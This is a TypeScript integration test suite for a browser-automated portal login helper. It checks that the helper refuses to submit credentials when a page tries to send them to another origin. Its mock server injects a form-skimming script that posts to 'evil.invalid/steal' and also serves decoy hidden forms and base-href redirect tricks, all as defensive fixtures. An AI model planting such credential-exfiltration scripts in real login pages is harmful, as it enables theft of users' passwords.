import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import {
  chmodSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import type { IncomingMessage, ServerResponse } from "node:http";
import { join } from "node:path";
import { credentialLoader } from "../src/credentials.ts";
import { securityKeychainAdapter } from "../src/keychain.ts";
import { runLoginHelper } from "../src/login-helper.ts";
import type { ReadAcl } from "../src/root-config.ts";
import { IsoTimestamp, readRuleEntry } from "../src/rules.ts";
import type {
  BypassScenario,
  ChromiumPortalFixture,
} from "./support/chromium-portal-fixture.ts";
import {
  createChromiumPortalFixture,
  readRequestBody,
  renderBypassScenario,
  renderLoginForm,
  renderSsoChooser,
} from "./support/chromium-portal-fixture.ts";
import { testFolder } from "./support/test-folder.ts";

const passwordEnvVar = "COMPASS_LOGIN_PASSWORD";

type Scenario =
  | "happy"
  | "cross-origin-post"
  | "mfa"
  | "captcha"
  | "wrong-password"
  | "selector-drift"
  | "two-step-saml"
  | "two-step-cross-origin"
  | BypassScenario;

const fixedClock = (): IsoTimestamp => {
  const parsed = IsoTimestamp.parse("2026-12-15T12:00:00.000Z");
  if (!parsed.ok) throw new Error(parsed.reason);
  return parsed.value;
};

const readOnlyAcl: ReadAcl = () =>
  Promise.resolve({
    ok: true,
    value: [
      { principal: "user:owner", action: "allow", permissions: ["read"] },
    ],
  });

const defaultSelectors = {
  usernameInput: "#username",
  passwordInput: "#password",
  submitButton: "#submit",
  postLoginMarker: "#portal-home",
  mfaMarker: "#mfa-challenge",
  captchaMarker: "#captcha-challenge",
  errorMarker: "#login-error",
};

let envFixture: ChromiumPortalFixture | undefined;
let activeScenario: Scenario = "happy";

function requireFixture(): ChromiumPortalFixture {
  if (envFixture === undefined)
    throw new Error("Chromium portal fixture was not initialized.");
  return envFixture;
}

beforeAll(async () => {
  envFixture = await createChromiumPortalFixture(handleRequest);
});

afterAll(async () => {
  if (envFixture !== undefined) await envFixture.close();
});

function handlePostLogin(res: ServerResponse): void {
  switch (activeScenario) {
    case "happy":
    case "two-step-saml":
      res.writeHead(302, {
        Location: "/portal",
        "Set-Cookie": [
          "cpsid_portal=golden_session_42; Path=/; HttpOnly; Secure",
          "tracker=third_party; Domain=evil.invalid; Path=/",
        ],
      });
      res.end();
      return;
    case "mfa":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="mfa-challenge">Enter OTP</div></body></html>',
      );
      return;
    case "captcha":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="captcha-challenge">Verify human</div></body></html>',
      );
      return;
    case "wrong-password":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="login-error">Invalid credentials</div><input id="password" type="password" /></body></html>',
      );
      return;
    case "selector-drift":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="unexpected-layout">Changed UI</div></body></html>',
      );
      return;
    case "cross-origin-post":
    case "two-step-cross-origin":
    case "decoy-hidden-form":
    case "form-attribute-redirect":
    case "base-href-relative-action":
    case "decoy-hidden-alternate":
    case "empty-formaction-base-href":
      res.writeHead(400);
      res.end("unexpected post");
      return;
    default: {
      const unhandled: never = activeScenario;
      throw new Error(`Unhandled scenario: ${String(unhandled)}`);
    }
  }
}

function handleGetLogin(res: ServerResponse): void {
  res.writeHead(200, { "Content-Type": "text/html" });
  if (activeScenario === "two-step-saml") {
    res.end(renderSsoChooser("/login?handler=SamlSignInAnotherWay"));
    return;
  }
  if (activeScenario === "two-step-cross-origin") {
    res.end(renderSsoChooser(`${requireFixture().crossOriginText}/steal`));
    return;
  }
  if (
    activeScenario === "decoy-hidden-form" ||
    activeScenario === "form-attribute-redirect" ||
    activeScenario === "base-href-relative-action" ||
    activeScenario === "decoy-hidden-alternate" ||
    activeScenario === "empty-formaction-base-href"
  ) {
    const env = requireFixture();
    res.end(
      renderBypassScenario(
        activeScenario,
        env.portalOriginText,
        env.crossOriginText,
      ),
    );
    return;
  }
  const extraScript =
    activeScenario === "cross-origin-post"
      ? `<script>
          document.querySelector("form").addEventListener("submit", (e) => {
            e.preventDefault();
            fetch("https://evil.invalid/steal", { method: "POST", body: "x" }).catch(() => {});
          });
        </script>`
      : "";
  res.end(renderLoginForm("/login", extraScript));
}

async function handleRequest(
  req: IncomingMessage,
  res: ServerResponse,
): Promise<void> {
  const url = req.url ?? "/";
  if (req.method === "GET" && url === "/login") {
    handleGetLogin(res);
    return;
  }
  if (req.method === "POST" && url === "/login?handler=SamlSignInAnotherWay") {
    await readRequestBody(req);
    res.writeHead(200, { "Content-Type": "text/html" });
    res.end(
      renderLoginForm(
        "/login",
        "",
        '<button id="button1" type="submit" formaction="/login?handler=Login">Sign in</button>',
      ),
    );
    return;
  }
  if (
    req.method === "POST" &&
    (url === "/login" || url === "/login?handler=Login")
  ) {
    await readRequestBody(req);
    handlePostLogin(res);
    return;
  }
  if (req.method === "GET" && url === "/portal") {
    res.writeHead(200, { "Content-Type": "text/html" });
    res.end('<html><body><main id="portal-home">Welcome</main></body></html>');
    return;
  }
  res.writeHead(404);
  res.end("not found");
}

function setupCaseFixture(
  caseRoot: string,
  selectorOverrides: Readonly<Record<string, string>> = {},
): {
  readonly configPath: string;
  readonly ephemeralRoot: string;
  readonly fakeSecurityPath: string;
  readonly capturedKeychainPath: string;
} {
  const etcDir = join(caseRoot, "etc");
  const stateDir = join(caseRoot, "state");
  const ephemeralRoot = testFolder("cp-");
  mkdirSync(etcDir, { recursive: true, mode: 0o700 });
  mkdirSync(stateDir, { recursive: true, mode: 0o700 });
  chmodSync(ephemeralRoot, 0o700);

  const env = requireFixture();
  const configPath = join(etcDir, "login.json");
  writeFileSync(
    configPath,
    `${JSON.stringify({
      portalOrigin: env.portalOriginText,
      loginPath: "/login",
      username: "parent@portal.example",
      chromiumExecutablePath: env.chromeWrapperPath,
      lockFilePath: join(stateDir, "helper.lock"),
      circuitBreakerPath: join(stateDir, "circuit.json"),
      timeoutMilliseconds: 20_000,
      selectors: { ...defaultSelectors, ...selectorOverrides },
    })}\n`,
  );
  chmodSync(configPath, 0o400);

  const capturedKeychainPath = join(caseRoot, "keychain-stdin.txt");
  const fakeSecurityPath = join(caseRoot, "fake-security.sh");
  writeFileSync(
    fakeSecurityPath,
    `#!/bin/sh\ncat > ${JSON.stringify(capturedKeychainPath)}\nexit 0\n`,
  );
  chmodSync(fakeSecurityPath, 0o700);
  return { configPath, ephemeralRoot, fakeSecurityPath, capturedKeychainPath };
}

async function runIntegrationCase(
  fixture: ReturnType<typeof setupCaseFixture>,
  secretPassword: string,
  includeSpki: boolean,
): Promise<{ readonly exitCode: number; readonly stderrText: string }> {
  const env = requireFixture();
  const stderrLines: string[] = [];
  const uid = process.getuid ? process.getuid() : 0;
  const exitCode = await runLoginHelper(["--login"], {
    configPath: fixture.configPath,
    expectedUid: uid,
    rootChainBoundary: env.suiteRoot,
    readAcl: readOnlyAcl,
    loadLoginCredentials: credentialLoader({
      [passwordEnvVar]: secretPassword,
    }),
    keychain: securityKeychainAdapter({
      executablePath: fixture.fakeSecurityPath,
    }),
    clock: fixedClock,
    writeStderr: (line) => {
      stderrLines.push(line);
      return Promise.resolve();
    },
    ...(includeSpki ? { spkiAllowlist: [env.spkiHash] } : {}),
    ephemeralRoot: fixture.ephemeralRoot,
    ...(process.platform === "linux" ? { disableSandboxForTest: true } : {}),
  });
  return { exitCode, stderrText: stderrLines.join("") };
}

function assertExpectedExit(
  exitCode: number,
  expectedExit: number,
  stderrText: string,
): void {
  if (exitCode !== expectedExit) {
    throw new Error(
      `Expected exit ${String(expectedExit)}, received ${String(exitCode)}. Raw stderr:\n${stderrText}`,
    );
  }
  expect(exitCode, stderrText).toBe(expectedExit);
}

async function runScenarioCase(
  caseName: string,
  scenario: Scenario,
  secretPassword: string,
  options: {
    readonly includeSpki?: boolean;
    readonly selectorOverrides?: Readonly<Record<string, string>>;
  } = {},
) {
  const env = requireFixture();
  activeScenario = scenario;
  env.resetCrossOriginHits();
  const caseRoot = join(env.suiteRoot, caseName);
  mkdirSync(caseRoot, { recursive: true, mode: 0o700 });
  const fixture = setupCaseFixture(caseRoot, options.selectorOverrides ?? {});
  try {
    const result = await runIntegrationCase(
      fixture,
      secretPassword,
      options.includeSpki ?? true,
    );
    expect(result.stderrText).not.toContain(secretPassword);
    expect(readdirSync(fixture.ephemeralRoot)).toEqual([]);
    const keychainLine =
      result.exitCode === 0
        ? readFileSync(fixture.capturedKeychainPath, "utf8")
        : "";
    return { ...result, keychainLine };
  } finally {
    rmSync(fixture.ephemeralRoot, { recursive: true, force: true });
  }
}

function assertMintedGoldenSession(
  exitCode: number,
  stderrText: string,
  keychainLine: string,
): void {
  assertExpectedExit(exitCode, 0, stderrText);
  expect(JSON.parse(stderrText.trim())).toEqual({
    outcome: "minted",
    code: null,
    repair: null,
  });
  expect(stderrText).not.toContain("golden_session_42");
  const expectedEncoded = Buffer.from(
    "cpsid_portal=golden_session_42",
    "utf8",
  ).toString("base64");
  expect(keychainLine).toBe(
    `add-generic-password -U -s "compass.session" -a "${requireFixture().portalOriginText}" -w "b64:${expectedEncoded}"\n`,
  );
}

describe("Chromium loopback HTTPS integration", () => {
  test("mints session cookie, writes compass.session golden vector, wipes ephemeral profile, and prints 0 secret bytes", async () => {
    const { exitCode, stderrText, keychainLine } = await runScenarioCase(
      "case-happy",
      "happy",
      "very-secret-portal-password",
    );
    assertMintedGoldenSession(exitCode, stderrText, keychainLine);
  }, 30_000);

  test.each([
    [
      "cross-origin-post",
      true,
      4,
      "unexpected-origin",
      "DOMAIN_COMPASS_LOGIN_HANDOFF",
    ],
    ["mfa", true, 4, "mfa-wall", "DOMAIN_COMPASS_LOGIN_HANDOFF"],
    ["captcha", true, 4, "captcha-wall", "DOMAIN_COMPASS_LOGIN_HANDOFF"],
    [
      "wrong-password",
      true,
      4,
      "credentials-rejected",
      "DOMAIN_COMPASS_LOGIN_HANDOFF",
    ],
    [
      "selector-drift",
      true,
      4,
      "selector-drift",
      "DOMAIN_COMPASS_LOGIN_HANDOFF",
    ],
    ["happy", false, 75, "tls-error", null],
  ] as const)(
    "fails closed on %s (spki=%s) with exit %d and outcome %s",
    async (
      scenario,
      includeSpki,
      expectedExit,
      expectedOutcome,
      expectedCode,
    ) => {
      const { exitCode, stderrText } = await runScenarioCase(
        `case-${scenario}-${includeSpki ? "spki" : "nospki"}`,
        scenario,
        "never-leak-this-password",
        { includeSpki },
      );
      assertExpectedExit(exitCode, expectedExit, stderrText);
      const parsed: unknown = JSON.parse(stderrText.trim());
      expect(parsed).toMatchObject({
        outcome: expectedOutcome,
        code: expectedCode,
      });
      if (scenario === "cross-origin-post") {
        expect(String(readRuleEntry(parsed, "repair"))).toContain(
          "Blocked cross-origin POST",
        );
      }
    },
    30_000,
  );

  test("completes two-step SAML chooser via alternateSignInButton and mints compass.session", async () => {
    const { exitCode, stderrText, keychainLine } = await runScenarioCase(
      "case-two-step-saml",
      "two-step-saml",
      "two-step-secret-password",
      {
        selectorOverrides: {
          alternateSignInButton: "input.alt-signin",
          submitButton: "#button1",
        },
      },
    );
    assertMintedGoldenSession(exitCode, stderrText, keychainLine);
  }, 30_000);

  test.each([
    [
      "two-step-cross-origin",
      { alternateSignInButton: "input.alt-signin" },
      "Alternate sign-in button targets unexpected origin",
    ],
    [
      "decoy-hidden-form",
      {
        usernameInput: ".username",
        passwordInput: ".password",
        submitButton: ".submit",
      },
      "Login form action targets unexpected origin",
    ],
    [
      "form-attribute-redirect",
      {},
      "Login form action targets unexpected origin",
    ],
    [
      "base-href-relative-action",
      {},
      "Login form action targets unexpected origin",
    ],
    [
      "decoy-hidden-alternate",
      { alternateSignInButton: "input.alt-signin" },
      "Alternate sign-in button targets unexpected origin",
    ],
    [
      "empty-formaction-base-href",
      {},
      "Login submit button targets unexpected origin",
    ],
  ] as const)(
    "refuses %s before filling or clicking with unexpected-origin and zero cross-origin hits",
    async (scenario, selectorOverrides, expectedRepairFragment) => {
      const { exitCode, stderrText } = await runScenarioCase(
        `case-${scenario}`,
        scenario,
        `bypass-secret-${scenario}`,
        { selectorOverrides },
      );
      assertExpectedExit(exitCode, 4, stderrText);
      const parsed: unknown = JSON.parse(stderrText.trim());
      expect(parsed).toMatchObject({
        outcome: "unexpected-origin",
        code: "DOMAIN_COMPASS_LOGIN_HANDOFF",
      });
      const repair = String(readRuleEntry(parsed, "repair"));
      expect(repair).toContain(expectedRepairFragment);
      expect(repair).not.toContain("Blocked cross-origin POST");
      expect(requireFixture().getCrossOriginHits()).toBe(0);
    },
    30_000,
  );
});
